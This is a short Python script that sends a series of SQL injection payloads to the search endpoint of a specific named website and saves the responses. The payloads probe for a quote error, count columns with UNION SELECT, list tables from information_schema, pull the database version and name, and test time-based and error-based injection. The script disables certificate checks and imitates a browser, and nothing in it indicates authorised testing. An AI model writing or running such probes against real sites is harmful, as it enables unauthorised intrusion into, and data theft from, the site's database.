import json,sys,requests
requests.packages.urllib3.disable_warnings()
sl=sys.argv[1] if len(sys.argv)>1 else "H"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
S=requests.Session(); S.headers.update({"User-Agent":UA,"Accept":"application/json,*/*","Accept-Language":"en-CA,en;q=0.9"})
B="https://seeds.ca/app/q/index.php"
def log(*a): print(*a,flush=True)
P={
"H":[("nomatch","qqqzzzxx"),
     ("quote","tomato'"),
     ("u5","x%') UNION SELECT 'MMX',2,3,4,5-- -"),
     ("u6","x%') UNION SELECT 'MMX',2,3,4,5,6-- -"),
     ("u7","x%') UNION SELECT 'MMX',2,3,4,5,6,7-- -"),
     ("tbl","x%') UNION SELECT table_name,2,3,4,5,6 FROM information_schema.tables-- -"),
     ("ver","x%') UNION SELECT @@version,2,3,4,5,6-- -"),
     ("db","x%') UNION SELECT database(),2,3,4,5,6-- -"),
     ("time","x%' OR SLEEP(3) OR '1'='1"),
     ("err","x%' AND extractvalue(1,concat(0x7e,@@version)) AND '1'='1")],
}
out={"slice":sl,"res":{}}
for tag,payload in P[sl]:
    d={"qcmd":"srcCultivars","sSrch":payload,"qfmt":"json"}
    try: r=S.post(B,data=d,timeout=40,verify=False)
    except Exception as e: out["res"][tag]={"err":str(e)[:100]}; log("ERR",tag,str(e)[:80]); continue
    b=r.text; rec={"s":r.status_code,"len":len(b),"body":b[:6000],"payload":payload}
    out["res"][tag]=rec
    log("POST",tag,rec["s"],rec["len"],"|",b[:180].replace("\n"," "))
json.dump(out,open("seeds5_out_%s.json"%sl,"w"),indent=1); log("DONE")
